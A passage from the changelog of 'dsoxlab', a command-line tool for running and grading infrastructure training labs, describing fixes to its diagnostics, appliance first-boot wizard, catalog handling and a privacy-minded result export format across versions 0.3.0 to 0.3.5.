  active one, and `doctor` no longer paints "0 labs" red right after a
  successful install.
- **The welcome screen now only addresses whoever it concerns.** It offered
  eleven next commands and named seven infrastructure terms (`provider`,
  `hypervisor`, `provision`, `terraform`, `kvm`…) to someone who has installed
  nothing yet, plus a 94-character shell loop. The first command offered is now
  `dsoxlab demo`, which clones nothing; the machines block only appears when the
  active catalog declares them (`infra.hosts` non-empty, `doctor`'s own
  criterion); the loop is gone. 42 lines become 23, eleven commands become four,
  and labels are no longer cut mid-line.

- **An empty catalog finally says why.** "No lab found." with exit code 0 was
  the answer `list-labs`, `status`, `progress` and `scores` gave on a machine
  with no catalog: a light screen, and a dead end. Three causes lead there, and
  each now carries its next step: no active catalog, a catalog declaring none,
  or `lab.yaml` files that raise while parsing. The last case **names the
  offending files**, which was the costliest symptom to diagnose in the whole
  contract. Exit codes are unchanged, and everything goes to stderr: `dsoxlab
  list-labs | grep` still receives labs and nothing else.
- **`doctor` no longer leaves a red row without a remedy.** Right after a
  successful install it painted "Labs detected ✘ KO, 0 labs" with an empty
  remediation column, which reads as a broken installation. The step now
  depends on the cause: install a catalog when there is none, fix the files
  when they raise. And the remediation column disappears when there is nothing
  to remedy: empty top to bottom, it took its share of the width and truncated
  the detail, which carries the component's version and path. No truncation
  left at 80 columns.

### Removed
### Fixed

- **A failing `terraform output` passed for "nothing is provisioned".** Met on a
  stack that was perfectly up, whose plugin cache had been emptied: `terraform
  output` answered `Required plugins are not installed`, both output readers
  swallowed it, and `infra status` concluded that the infrastructure was not
  provisioned, offering `dsoxlab provision`. That is the one thing not to do: it
  would have created a second copy of what was already running, and the removal
  command failed without saying why. The repository's own rule says a check that
  could not LOOK never concludes; this one concluded, and wrongly. The returned
  value is unchanged, because it feeds every caller: what changes is that the
  cause is now named, with the gesture that repairs it (`terraform init`
  reinstalls the providers).

- **`reset` destroyed the learner's work without asking.** `clean` confirms and
  takes `--yes`; `reset`, which does "clean + restart" and therefore takes away
  STRICTLY MORE, asked nothing. The asymmetry went the wrong way: the more
  destructive of the two was the silent one. Found with a lab in hand, on a
  file that had just been filled in. `reset` now confirms, takes `--yes/-y`
  like `clean`, and takes the repository lock only AFTER the answer, so that a
  question nobody can see never blocks another terminal.
- **`infra status` leaked raw logger lines** before saying the same thing
  properly: one `WARNING … Host x.lab has no IP` per host, then "this lab needs
  a VM, and none is running". Lowering the level would have lost a real signal,
  because the two cases do not look alike: with NO Terraform output at all,
  nothing is provisioned, which is the normal state before `provision` and
  which the caller already reports; with outputs that do not carry THIS host,
  the stack is up and a machine is missing. The first case is now an `info`
  (still in the journal, shown with `-v`), the second stays a warning and names
  the hosts Terraform does know.

- **`validate-structure` reported pytest's own `.pyc` files as undeclared
  fixtures.** The exemption covered hidden files only, and `__pycache__` is not
  hidden: it appears as soon as an author plays the solution of their own lab.
  Measured on 2026-10-16, that made 24 findings on
  `devsecops-dsoxlab-training`, all of them `.pyc`, on a catalog that is
  otherwise spotless. A control that cries false on the most disciplined
  repository is the surest way to have it unlearned. What a TOOL writes
  (`__pycache__`, `.pytest_cache`, `.ruff_cache`, `*.pyc`, `*.pyo`) is now
  exempt, exactly like a hidden file.

- **A relayed failure message counted as untranslated**, forever. Seven
  kubernetes labs write a helper that receives the message as a parameter
  (`def _json(host, args, absent): assert res.rc == 0, absent`); the callers
  pass a `message(en=…, fr=…)`, so the learner does read their own language,
  but the assertion itself only sees a name. `instructor audit` now has a
  third category, `indirects`, counted neither as bilingual nor as
  monolingual, and the "mixed languages" finding ignores them. Counting them
  as monolingual left seven permanently red lines in a finished catalog, and a
  check you learn to ignore no longer checks anything; counting them as
  bilingual would be worse, since assigning a French string to a variable
  would be enough to turn green. Only a bare name, attribute or subscript is
  indirect: a string, an f-string or a concatenation still carries a text and
  is still judged.

- **The pedagogical audit only counted assertions**, and therefore reported
  three catalogs as entirely bilingual while they still carried twenty-five
  French messages. `pytest.fail("…")` says exactly the same thing to the
  learner as `assert condition, "…"`, and it was invisible to the measurement.
  Measured on 2026-10-16 across the six catalogs: **256 explicit failures**,
  220 of them in the terraform catalog alone. `instructor audit` now counts
  both forms, including `fail(reason=…)` and `fail` imported directly, and a
  failure with no message is still counted as mute rather than dropped. This
  is the module's own rule applied to itself: a check that does not look never
  concludes green.

- **`scripts/check-release.py` took a Dependabot run for the CI** and refused a
  healthy tag. GitHub triggers runs of its own under the `dynamic` event
  (Dependabot Updates, Dependency Graph): they attempt a dependency update,
  they do not build the commit. Measured on `2dffd98`, one failing `uv in /.
  - Update` reported a red CI while all nine `push` workflows were green. They
  are now out of the verdict but still in the report, because a check that
  gets its subject wrong costs more than no check: you learn to override it,
  and the day it is right nobody listens.

- **`doctor` now checks the Ansible collections the catalog needs**, reported by
  two users on `kubernetes-dsoxlab-training#94`: on a fresh machine, **every**
  lab of that catalog failed on `run` with `couldn't resolve module/action
  'community.general.modprobe'`. The cause fits in one sentence: `ansible-core`
  only ships `ansible.builtin`, a collection is not a Python package, and
  nothing installed it. The maintainer could not reproduce it, for an
  instructive reason: his machine carried twelve collections accumulated over
  years of work. That is the textbook defect you never see at home, and exactly
  what a diagnostic exists to say in your place.

  The check reads what the catalog itself declares, never a list written in
  dsoxlab: its root `requirements.yml` first, the Ansible convention, which also
  carries the version bounds; failing that, the FQCN modules called by the
  playbooks dsoxlab plays itself (`setup.yaml`, `cleanup.yaml`, `shared/`). Both
  sources are read, because each catches what the other misses: a lookup
  declared but never visible as a `module:`, and a module added to a `setup.yaml`
  without anybody completing the list. What a lab's `solution/` calls does not
  count: that is the learner's work, and often the very subject of the lab.

  A missing collection is named **with the file that requires it**, and `--fix`
  plays `ansible-galaxy collection install -r <the catalog's requirements.yml>`
  when that file exists: it bounds the versions, and installing the bare name
  would pull the latest published one. The kubernetes catalog writes down why,
  in that very file: its 37 labs were validated against `community.general`
  11.4.7, two majors before the latest. A diagnostic must not make anyone
  install a version nobody has played. When `ansible-galaxy` does not answer,
  the check reports `unknown`, never green, and `doctor --strict` has its own
  exit code (`10`) for that.

  Measured on the six catalogs: 8 collections required on `ansible`, 3 on
  `linux`, 1 on `kubernetes`, none beyond `ansible.builtin` on `devsecops`, and
  the check does not appear at all on `terraform` and `python`, which have no
  `vm` labs.

- **The course navigation bar suggested a command that went elsewhere.** It
  printed "→ dsoxlab course --next"; typing it gave "No active lab in session",
  or worse, section 1 of a **different** lab, the one the context still held as
  active. Rendering did pass the lab id to the translated string: neither
  language placed it, and the parameter was silently dropped. Both gestures now
  name their lab.
  Two guards come out of it, because the defect was invisible to review and to
  tests alike: **every parameter passed to `_()` must be placed by the
  string**, in both languages, and **every command quoted in a message must
  exist**, with the options it advertises, checked against the Typer object
  rather than a hand-kept list. The first one found two more silently ignored
  parameters.


- **The course reading position now follows its lab.** It was global: a learner
  reading section 8 of one course, then opening another lab's course, landed
  straight on section 8 of that one, with no table of contents and no
  introduction; and if the new course had fewer sections, they got the
  end-of-course panel, "congratulations", without having read a thing. Found by
  playing two labs in a row.
- **`check` groups failures that share a cause.** On a lab whose fixture is not
  in place, all five tests return the same "run dsoxlab run first": it was
  printed five times, over ten lines.

- **Four symbols no caller had**, and one `if True:` in `infra/ansible.py` that
  guarded nothing while indenting 20 lines: `inventaire_du_socle` (an identity
  function), `rapport_sans_journal`, `lab_state.ETATS`, and
  `config.set_active_target`, which duplicated `write_context`.
  `terraform.get_outputs` and `provider_dir` are kept on reprieve, with a
  written reason: `infra/` is the layer lab repositories import, and
  `containers-dsoxlab-training` could not be cloned to check.

## [0.3.5] - 2026-10-12

### Fixed

- **A failed `vm` lab said nothing about why.** `setup.yaml failed … (rc=4,
  status=failed). Stats: {}` was all a learner got — and all the maintainer
  got too, which left
  [kubernetes#94](https://github.com/stephrobert/kubernetes-dsoxlab-training/issues/94)
  undiagnosable for two days. dsoxlab knew: ansible-runner sends it a
  `runner_on_failed` event carrying the task name, the host and the message,
  and `PlaybookResult` already captured the whole output. Both were dropped,
  and the artifact directory was deleted on return. The failure now reports
  **the failing task, the host and ansible's own message**; when no event was
  emitted at all — which is exactly what `Stats: {}` means — it falls back to
  the last meaningful lines of ansible's output; and the full trace is kept
  under `~/.local/state/dsoxlab/ansible/`, timestamped so a second attempt
  does not overwrite the first.

## [0.3.4] - 2026-10-10

### Added

- **`dsoxlab` typed on its own now guides you.** It used to print Typer's
  help — twenty-five commands in a row, with no hint of the first move. For
  someone opening the appliance's terminal and typing the only word they know,
  that is a wall. The welcome screen states the machine's state in one line,
  then offers **the moves that match that state**: install a catalog when
  there is none, choose an active one when none is, list and play labs when
  everything is ready. It ends with the whole path, from an empty machine to a
  graded lab — because dsoxlab's error messages each name the next step, but
  you have to meet them one at a time to discover them. `dsoxlab --help` still
  gives the full list, one keystroke away.
- **The first-boot wizard asks whether you want the desktop.** XFCE costs
  about 700 MB of download, as much on disk, and a share of the memory and
  CPU the lab machines will want. `30-premier-demarrage.sh` already tested
  `DSOXLAB_APPLIANCE_DESKTOP`, but nothing set it. Answering « no » now skips
  the step — and the appliance says so at the next boot rather than silently
  landing on a console.

### Fixed

- **The desktop could never install on a machine without nested
  virtualisation**, which is VirtualBox out of the box — the most common case
  for a learner. `apt-get update` lived *inside* the `if [ -e /dev/kvm ]`
  branch, while the build deliberately strips `/var/lib/apt/lists/*` to keep
  the image light. With no index, step 4 looked for `xfce4` in an empty
  catalogue and failed **at every boot**, always with the same message. The
  index is now rebuilt for everyone, as a step of its own, before anything is
  installed. Reproduced in two QEMU machines built from the published 0.3.3
  image — one with `/dev/kvm`, one without — which is what separated the cause
  from the symptom.
- **Nothing said *why* it had failed.** The output of `apt` goes to the
  service's standard output, so to the journal and the **serial** console; the
  VM's own window, `/dev/tty1`, only ever received the step headings. The whole
  diagnosis existed somewhere nobody looks. Each step now writes its output to
  `/var/log/dsoxlab/<step>.log`, and on failure the window gets the error
  lines, the path to the full trace, and **the probable cause named** when the
  pattern is recognisable: an empty package index, no DNS, an unreachable
  mirror, a full disk, a held apt lock, a package conflict. An unrecognised
  message gets no invented cause — only its raw output.
- **The closing message said nothing actionable.** « configuration INCOMPLÈTE —
  bureau — elle recommencera au prochain démarrage » read as punctuation, named
  no subject, and left the reader unsure whether to act. It now lists each
  failed step with what it costs (« the machine boots to a console, without
  XFCE »), the two things to do, and the fact that nothing is lost.

- **The graphical login could not be opened at all.** `chage -d 0 student`
  forces a password change at first login; in a text console PAM carries that
  dialogue fine, but LightDM's greeter announces « Changing password for
  student » and then fails, with no visible way out. The appliance shipped
  with a desktop nobody could log into. The password is now chosen by the
  **first-boot wizard**, in a console, before `getty` and before LightDM even
  exists. With no answer — an unattended boot — the expiry is lifted anyway
  and the default password stays, because a machine whose session cannot be
  opened is worse than one whose password is known; but the appliance **says
  so**, on screen and in the message of the day, instead of keeping quiet.
- **Waiting for the network did not measure what the next step needs.** It
  waited for `deb.debian.org` to *resolve*, while the step right after it
  installs dsoxlab from **PyPI** — and a resolution is not a connection: a
  local resolver can answer before the default route exists. It now waits for
  both destinations, over HTTPS, and names the one that is missing.

- **`dsoxlab` was not on the PATH of a desktop terminal.** `uv` installs its
  tools into `~/.local/bin`, and Debian's `.profile` adds that directory to
  the PATH — but `.profile` is only read by a **login** shell. A terminal
  opened from the XFCE desktop is an interactive *non-login* shell: it reads
  `~/.bashrc`, which did not touch the PATH. So `~/.local/bin/dsoxlab` existed
  and `dsoxlab` answered « command not found », in the one window where a
  learner is going to type it. The first-boot configuration used `bash -lc`,
  which is why the recipe never saw it. `~/.bashrc` now extends the PATH, and
  the build fails if `uv` stays unreachable from a non-login shell.



- **The catalog registry listed three catalogs out of six**, and pointed
  `terraform` at a renamed repository. `kubernetes`, `devsecops` and `python`
  were missing entirely, so `dsoxlab catalog list` showed a learner half of
  what exists; and `terraform-training` is now only a redirect to
  `terraform-dsoxlab-training`, which works until the old name disappears.
  Every entry has been checked against the GitHub API: the repository exists,
  it is public, and the URL is the canonical name.
- **The interface stayed in English although the wizard had been told
  « français ».** `DSOXLAB_LANG` was written to `~/.profile`, which a desktop
  terminal never reads — the same defect as the PATH, found on the same
  screenshot. It now goes to `/etc/environment`, which PAM reads for every
  session: console, SSH and graphical.
- **A catalog installed by URL was still offered as installable.** The welcome
  screen compared identifiers, while `catalog add <url>` names a catalog after
  its URL and `catalog add <name>` after the manifest. The comparison is now
  made on the repository URL, which does not depend on how it was installed.

### Documentation

- **Running KVM inside VirtualBox behaves badly, and the page now says so
  before you tick the box.** Measured on 2026-10-10: `provision` creates all
  three machines in two seconds, then one burns a whole core at 100% without
  ever allocating its memory, and the appliance eventually freezes — unchanged
  by 16 GB of RAM and 8 vCPUs. The page gives the two solid paths for `vm`
  labs and states that `shell` labs are unaffected. The work to improve this
  is under way.
- VirtualBox's Processor tab is documented **in full, with a screenshot**: not
  only nested virtualisation, but the two settings an import can leave
  anywhere — one left 1 vCPU and a Processing Cap at 1%, at which point the
  machine is not slow, it is unusable. Plus the host key needed to reach a
  text console, and how to change it on a keyboard without a right Ctrl.

## [0.3.3] - 2026-10-09

### Fixed

- **The appliance asked nobody, and arrived in QWERTY** (images up to 0.3.2).
  A **first-boot wizard** now asks for the keyboard layout, the timezone and
  dsoxlab's interface language, on the machine's own console, **before** the
  login prompt — the pattern of an operating system's initial setup. The menus
  are numbered because digits sit in the same place on every layout: answering
  « 2 » works whatever keyboard the machine believes it has, which is precisely
  the problem being solved. Without an answer it falls back after 30 seconds, so
  a boot with nobody watching — this image's own CI, a remote server — is never
  blocked, and `dsoxlab.oobe=0` on the kernel command line skips it entirely.
  The image still ships **French AZERTY** as its default.
- **The 0.3.2 keyboard fix did not work**, and the fix is now verifiable. That
  release declared three debconf keys where Debian documents one; a value a
  `select` refuses makes the default win silently under `priority=critical`, and
  the published image carried `XKBLAYOUT="us"`. The layout is now written
  **after** the installation, in `10-base.sh`, where the build checks what it
  wrote and **fails** if it is not `fr` — measured in a locally built image
  before publishing anything.
- **The first boot spoke where nobody was looking**, and both orders of
  `console=` had that defect. The serial port keeps `/dev/console`, so the full
  journal stays available to CI and to remote diagnosis; the VM window gets what
  the script writes to `/dev/tty1` explicitly; the login prompt carries the
  current step through `/etc/issue`. Three audiences, three paths, none of them
  depending on which console came last on the kernel command line.
- **Three unpinned installations** that OpenSSF Scorecard reported, and it was
  right: `uv` arrived by `curl | sh` in the image, Packer by an unpinned
  third-party apt repository in CI, and the KVM job resolved its dependencies
  freely with `pip install .`. All three now use the pattern this repository
  already applies to actionlint and trufflehog — declared version, downloaded
  artifact, checksum verified against the published file — and the KVM job
  installs exactly what `uv.lock` describes.

- **`doctor --fix` proposed `apt install` on Fedora** (issue #296), where that
  command does not exist. The remediations now pick the package manager of the
  machine they run on, and with it the right package names: `virsh` comes from
  `libvirt-client` — pulled in by `libvirt` — `qemu-utils` is called `qemu-img`,
  and `genisoimage` no longer exists on Fedora 43, where `xorriso` provides the
  `xorrisofs` that the check accepts. Names read from `dnf repoquery` on
  Fedora 43 and AlmaLinux 10, not from memory. apt stays the default when
  neither is found.

### Changed

- **The appliance declares a 64 GiB disk** instead of 20. A qcow2 holds what it
  contains and not what it declares, so the download does not grow — but 20 GiB
  did not hold a kubeadm cluster from the Kubernetes catalog, the base images of
  two other catalogs and the learner's own work at the same time. Growing the
  disk afterwards means resizing the partition *and* the filesystem inside the
  VM: a thing nobody should have to know in order to follow a course.
- **The KVM job no longer depends on a Debian mirror being up.** It fetches the
  base image itself, with retries and two fallback mirrors, serves it over the
  loopback interface and hands the address to the test stack through
  `providers.kvm.image_url_<distro>` — the override the contract documents. The
  job measured mirror availability as often as it measured the template; it now
  measures only the template.

## [0.3.2] - 2026-10-09

### Fixed

- **The appliance arrived with a QWERTY keyboard, and could not be switched**
  (images up to 0.3.1). The image is now built with a **French AZERTY** layout,
  and ships `console-setup` and `keyboard-configuration` — without them,
  `loadkeys fr` answered `unable to open file fr`, there being no French layout
  on the disk at all. The layout stays a build variable (`-var keymap=us`), and
  the system locale stays English on purpose: an error message gets searched
  word for word in a search engine, which is the same reason dsoxlab's log is
  written in English. `fr_FR.UTF-8` is generated all the same, so switching is a
  command rather than a reinstall.
- **The first boot wrote its progress where nobody was looking.** Its service
  carries `StandardOutput=journal+console`, but the kernel command line read
  `console=tty0 console=ttyS0`, and `/dev/console` is the **last** console
  declared: everything went to the serial port, while the VM window showed only
  a login prompt. Reported as « I can't see the installation phase running, we
  see a login ». The order is reversed, so the window gets `/dev/console` and
  the serial keeps the kernel messages for CI and remote diagnosis. The first
  boot also writes its current step into `/etc/issue`, which `getty` re-reads at
  every prompt: pressing Enter now says where it stands, and a failure names the
  steps that failed instead of leaving an ordinary prompt.

- **The appliance build died on a single unreachable mirror** (build of v0.3.1).
  Its first network call resolves the Debian netinst ISO and its checksum from
  `cdimage.debian.org`; that host answered nothing for 135 seconds, and the job
  ended there — before Packer, before anything this repository controls. The
  release itself was fine and published on PyPI; the images were simply never
  built. The step now fetches `SHA256SUMS` **once** instead of twice, retries
  with a connect timeout, and falls back to Debian's other primary mirrors. An
  external dependency without a fallback is a single point of failure, however
  well the rest is pinned.

## [0.3.1] - 2026-10-09

### Added

- **A `shell` lab can prepare its terrain** (issue #298). It may carry
  `setup.yaml` and `cleanup.yaml`, the same playbooks a `vm` lab ships, played
  on `localhost` over a local connection: `run` after the fixtures, `clean`
  before removing the working directory, `reset` both. The playbooks receive
  `lab_id`, `lab_workdir` and `lab_state_dir`, a state directory outside the
  working directory, which `check` exports to the tests as `LAB_STATE_DIR`. The
  Terraform level exams need it to bring up machines, a shared store and a
  randomly drawn failure without handing it to the learner. A `shell` lab
  without these files is unchanged.

## [0.3.0] - 2026-09-30

### Fixed

- **The appliance images were named after the branch, not the version** (build of
  this release). A `workflow_dispatch` — the way a missed build is caught up —
  runs on `main`, and the images were therefore called
  `dsoxlab-appliance-main.ova`. They attached to the right Release all the same,
  so the documentation announced a file nobody could find. The name now comes
  from the **tag being targeted**, which is also what the attach step already
  used.
- **The appliance build refused instead of cleaning up** (build of this very
  release). Debian published a kernel between the ISO and the build: the
  installer lays down its own **explicitly**, so `apt-get autoremove` never
  touches it, and `full-upgrade` adds a newer one beside it. The cleanup script
  then exited 1 on its own guard — « more than one kernel installed » — which was
  right about the weight (170 MiB) and wrong about what to do. It now keeps the
  kernel that will boot, purges the others, and the guard checks the **result**.

### Added

- **`infra.bootstrap`: a catalogue's foundation, played once after provisioning**
  (issue #213). A Kubernetes catalogue must lay down a kubeadm cluster before any
  lab means anything — containerd, the `pkgs.k8s.io` repository, `kubeadm init`,
  a CNI, waiting for the node to be `Ready`. Several minutes, and that base
  belongs to the **catalogue**, not to any one lab.

  There was no hook after provisioning, so every `setup.yaml` had to include
  `../../shared/kubeadm-cluster.yml`. It worked, and it cost three things: an
  author can forget it, and their lab then fails on a bare machine without the
  message saying why; the relative path couples the lab to its depth under
  `labs/`, so reorganising sections breaks every `setup.yaml`; and `reset`
  replays the foundation, since the restore point is taken before `setup.yaml`.

  ```yaml
  infra:
    network: lab-k8s
    bootstrap: bootstrap.yaml     # played once, at the end of provision
  ```

  | Property | How |
  | --- | --- |
  | played **once** | its content is fingerprinted; while the fingerprint holds, `provision` does not replay it |
  | replayed when it **changes** | the only useful thing to do with a foundation that changed. The content decides, not the date — a `git clone` rewrites every date |
  | `provision --bootstrap` | replays it on demand, after a partial `destroy` |
  | a failure **fails** `provision` | exit code **11**: the machines are up and are not usable, because the labs assume this base |
  | declared and missing | `validate-structure` says so, and `provision` refuses to conclude — the same rule as a declared fixture |

  **The restore point becomes the right one, and no line was written for it.**
  `run` takes it just before `setup.yaml`, therefore after the foundation: a lab
  `reset` now returns to a healthy cluster rather than to a bare machine.

  The marker is written **after** a success, never before — the invariant the
  appliance taught us the hard way. Verified with a real Ansible run: a failing
  foundation leaves nothing behind, so it is replayed.

  Nothing here knows Kubernetes. A catalogue whose labs share a populated
  database, a directory or an artifact registry hits the same wall, and declares
  the same field.
- **A job provisions a real VM with the `kvm` template, then destroys it**
  (issue #243). `templates/terraform/kvm/` decides whether a VM boots, and no job
  ran it: "Terraform templates" stops at `validate`, and the five "Parcours on …"
  jobs never provision. The project has a rule for exactly this — **checking is
  not parsing** — and the cost was paid in #234, where a defect in the `os` block
  was found by a user, in production.

  The job exists because GitHub-hosted Linux runners carry `/dev/kvm` since April
  2024. It is careful because that is **not documented as supported**: the
  runners page mentions neither KVM nor nested virtualization, the documentation
  request (actions/runner-images#12933) is still unanswered, and reports say it
  is sometimes there and sometimes not.

  So the job cannot lie in either direction. `/dev/kvm` absent → it **says so**
  in the run summary and concludes nothing, without turning the build red for an
  infrastructure gap that is not ours. `/dev/kvm` present → it provisions for
  real, and any failure is a failure of the product. It is deliberately **not a
  required status check**, and it only runs on the paths that can break it —
  pulling a cloud image on a pull request that touches a translation would cost
  without teaching anything.

  What it exercises that nothing did: the template under `apply` rather than
  `validate`, a domain that must actually run, a host that must actually answer,
  and a `destroy` that must leave **nothing** behind — exit code 6, which no test
  covered either.
- **After `submit`, a link that carries the result to the catalogue's portal**
  (issue #270). A learner should not have to export then import by hand. The
  mechanism has to keep working in WSL, in VirtualBox, on a remote VM over SSH
  and on a cloud instance — where the browser is usually not on the same machine
  and the portal is usually not reachable from where the tool runs. A `localhost`
  bridge works in none of those cases; a link works in all of them.

  ```text
  Portal declared by this catalog:
    formation.example.org

  Nothing has been sent by dsoxlab. Open or copy this link to add the result:
  https://formation.example.org/my-learning/#dsoxlab=eyJzY2hlbWEiOiJkc294…
  ```

  **dsoxlab sends nothing, and tests assert it**: no `webbrowser.open`, no
  `xdg-open`, no request, no name resolved. The proof travels in a **fragment**,
  never a query string, so it appears in no server log, no reverse proxy and no
  CDN — and the host is printed on its own line, because what the eye reads of a
  600-character URL is its beginning.

  base64url without padding, **no compression**: the proof is under a kilobyte
  (measured: 434 characters of JSON, 579 encoded, against a 32 KB ceiling), and a
  decompressor at the far end would be an attack surface for nothing. It is the
  **same** Evidence v1 document as `export --lab`, with `count: 1` — one format,
  so a consumer that reads the file reads the link.

  Two decisions the issue asked to settle and document. The link is shown **after
  a failed attempt too**: a proof states what happened, a portal can turn
  failures into a revision queue, and showing only successes would manufacture a
  flattering history. And **no portal means no output at all** — no warning, no
  default address, because a catalogue without a portal is a normal case.

  A portal that does not pass the policy shows **no link**, only the reason, and
  points at `export --out`.
- **The project's invariants are written down, with the bug that revealed each
  one** (issue #200). Seventeen rules were being applied without ever having been
  stated: a probe that could not look does not conclude green, zero tests is not
  a score of zero, an address is not a machine, a marker of work done is only
  written when the work succeeded, human output is not the machine interface. They
  lived in code comments, test docstrings and CHANGELOG entries — each one
  discovered the day it was violated, and each one costing a bug to learn.

  `docs/design-principles.md` (EN + FR) states them in three families — measuring,
  saying it, the contract — and gives each one two things: **the incident** that
  revealed it, because a principle without its bug gets argued about, and **the
  test that holds it**, because a rule with no test is a rule waiting for its
  regression. Where nothing guards a rule yet, the page says so rather than
  implying otherwise; one entry says it today.

  It also writes what the project **promises** to whoever integrates it — the
  legacy of the closed #204: which contract changes are allowed without breaking
  v1, that `SCHEMA = 1` of the JSON output evolves independently of the package
  version, that the listed exit codes do not change meaning, and that the
  `kvm`/`incus` aliases of `runtime.type` are kept with no removal planned.

  `CONTRIBUTING.md` and the PR template point at the page rather than copying the
  list, which would drift. And a test keeps the page honest: every test it names
  must exist, both languages must name the same ones, and no invariant may appear
  without its incident.
- **A proof for one lab, as a file or a copy-paste** (issue #271). The link to a
  portal is the most direct way to hand a result over, and it is not enough: a
  terminal that does not make URLs clickable, a browser on another machine, an
  isolated environment, a trainer collecting proofs their own way, a learner
  archiving their own.

  ```bash
  dsoxlab export --lab lvm-extend-persist              # on stdout
  dsoxlab export --lab lvm-extend-persist -o proof.json
  ```

  `--lab` yields the **last recorded attempt** — what happened, not the
  best-looking result — in the **same** Evidence v1 document, with `count: 1`. A
  test asserts the envelope is identical: a second format would have forced every
  consumer to handle two of them to read the same thing. Measured on a real
  attempt: 434 characters of compact JSON, 579 encoded in base64url, where the
  portal accepts 32 KB.

  Three situations, three answers: an unknown lab exits 1 naming it, a lab never
  attempted exits 1 with a **different** message (an unknown lab is looked up, a
  missing proof is earned), and a `lab_type: validation` lab produces nothing —
  it defends a guide and grades nobody.

  `--out` writes the document to a file and leaves **standard output empty**, so
  a caller that redirects it gets JSON and nothing else. Nothing is overwritten
  without `--force` — a proof replaced in silence is a proof lost — a symbolic
  link is never followed, and the write is atomic. The file is not a secret
  either: `0600` is right for an `ssh_config` and wrong for a proof a trainer
  must be able to read without a `chmod` first.

  Same allowlist as the full export, and the same tests on this path too: a
  second producer of one document is a second place a field can leak from.
- **A catalogue declares its own learning portal** (issue #269). The portal that
  consumes a learner's results is not necessarily the site of dsoxlab's author:
  it may be a trainer's site, an internal platform, a static site, an LMS, a
  local portal — or none. The engine therefore carries **no training domain**,
  and the address is declared where the rest of the catalogue's identity lives.

  A root block rather than one more `repo.*` field, so that what comes next — a
  resume page, an expected format — fits without spreading `repo.*`:

  ```yaml
  learning:
    portal_url: https://formation.example.org/my-learning/
  ```

  **What the field does not say**: that dsoxlab sends anything — it never does —
  that the portal is reachable from the machine running the tool, that the
  browser runs there too, or that anyone approved it. It is *declared by this
  catalogue*, and that is how the CLI presents it. A catalogue without the block
  keeps working and nothing is displayed; two catalogues may declare two
  different portals.

  `https` only, through the single policy of #273 — no second parser, no second
  list of schemes. One documented exception, for whoever is writing a portal:
  with `DSOXLAB_PORTAL_LOCAL=1`, an `http` URL **towards localhost** is
  accepted, and nothing else even with the variable set. Two guards rather than
  one, and an environment variable rather than a contract field: the machine
  playing the lab decides, never the catalogue.

  `validate-structure` says it to the author, with the reason and without
  echoing the offending string. **Nothing touches the network** — no name
  resolved, no HEAD, no GET: otherwise a catalogue would make its author's CI
  reach the address of its choice. And nothing else belongs in `learning`: no
  token, API key, header, webhook or command. A versioned repository is no place
  for a secret.
- **`lab_type: validation` — a lab that defends a guide, and grades nobody**
  (issue #232). A fourth kind was already running in production without a name:
  a set of assertions defending the facts published in a guide, where a red
  test means the guide needs refreshing, not that a learner got something
  wrong. One such catalog says exactly that in its own header, two lines before
  declaring `category: validation` because it had to declare something.

  dsoxlab applied the whole teaching apparatus to them anyway — a score in the
  database, a place in the progression, hints billed against a grade. None of
  it means anything when the red accuses a **guide**.

  | What | On a `validation` lab |
  | --- | --- |
  | `check` | **unchanged** — running the tests is the whole point |
  | the score | **nothing** is written to `<catalog>/.dsoxlab.db` |
  | `scores`, `progress`, `next` | ignore it; `next` never proposes it |
  | `hint` | says there is nothing to find |
  | `validate-structure` | stops requiring the scale to add up |
  | `run` | **unchanged** — the machine and the work directory are still needed |

  Extending the existing enum rather than adding a field, and carrying it on
  the **lab** rather than the repository: a catalog can hold an infrastructure
  stack and, next to it, two suites of assertions — a repository-level flag
  would force one answer for the whole. The three published catalogs declare
  the value nowhere, so none of them changes behaviour.
- **`prerequisites`: what a capstone assumes, which `doc_url` cannot say**
  (issue #222). A lab carries a single `doc_url` — the lesson it proves — and
  that is exactly right for a micro-lab. A capstone crosses several subjects
  and can only name one, so the field is honestly filled and still
  under-announces what the lab covers: a reader concludes the CKA capstone is
  about troubleshooting, when it also requires fixing a CPU request, matching a
  volume and exposing a Service.

  ```yaml
  lab_type: capstone
  prerequisites:
    - cka-node-affinity
    - cka-pv-pvc-storageclass
  ```

  A list of several `doc_url` would answer half the question — "this lab proves
  these seven lessons", true and not very useful. Prerequisites say the
  **order**, which is the real information.

  `validate-structure` checks each id names a lab of the same catalog, and
  reports a lab naming itself. That check is the point: a prerequisite pointing
  at nothing breaks no test and fails no run — it shows an order that leads
  nowhere, which is the kind of mistake an author never finds. The field is
  also exposed in `--json`, since a field nobody can read serves nobody.

- **`dsoxlab export`: every result as a document, with nothing left to guess**
  (issue #265). The site will show what a learner has practised and proved,
  with no account and no server: results are exported from their machine and
  imported into their browser. That needs a document dsoxlab produces and the
  site reads without deriving anything.

  `scores --json` was a good base and left four things to guess. **The verdict
  was implicit** — a measured but failed attempt is recorded too, and the
  column is nevertheless called `validated_at`, so consumers had to derive
  validation from `passed_tests == total_tests`, a rule written nowhere. **The
  catalog was not named**, though ids are only distinct across catalogs by
  luck. **`lab_type` was missing**, though it decides whether a line reads as
  practice or as proof. And **the export was truncated** at twenty lines by
  default, fifty by the database, without saying so.

  `export` is a separate command rather than an option of `scores`, because
  `scores` is a display and this is a document. It is the **Evidence v1 contract**: `"schema":
  "dsoxlab-evidence-v1"` — a name, not a number, because this document leaves
  dsoxlab and `{"schema": 1}` does not say what it is the first schema *of*. It
  carries the producer and its version, the catalog's id and revision, and one
  line per result with `catalog`, `lab_type`, an explicit `validated`, the exam
  verdict when there is one, and `attempted_at` — a name that no longer
  presumes the outcome.

  **The catalog is untrusted input** — `dsoxlab catalog add <url>` clones an
  arbitrary git repository — and this document leaves the machine. It is
  therefore built from a **positive allowlist**, never by serialising an
  internal object and removing keys, and five negative tests pin what must
  never appear: absolute paths, `$HOME`, hostname, username, environment
  variables, raw pytest output, provider, target, inventory, SSH. `catalog.path`
  was in the first draft and was removed for exactly that reason — a path
  publishes a username, sometimes a surname.

  **The catalog's own identifiers are checked before they leave.**
  `catalog.id` comes from the catalog, and falls back to the directory name
  when `meta.yml` cannot be read — a directory name being free-form. Both cross
  the same trust boundary, so both are validated: 1 to 128 characters, no
  control character, no direction override, no zero-width character. A
  `catalog\u202egnp.exe` reads as `catalogexe.png` in a terminal while the data
  says otherwise, and the consuming portal rejects such ids anyway. The export
  **refuses** rather than sanitises: cleaning an id would break the link
  between a proof and the lab it attests.

  **No domain, site or URL appears in it**, and a test asserts it: dsoxlab
  produces a proof, it does not decide who consumes it. That is what lets a
  trainer other than this catalog's author use it, and what the issues on the
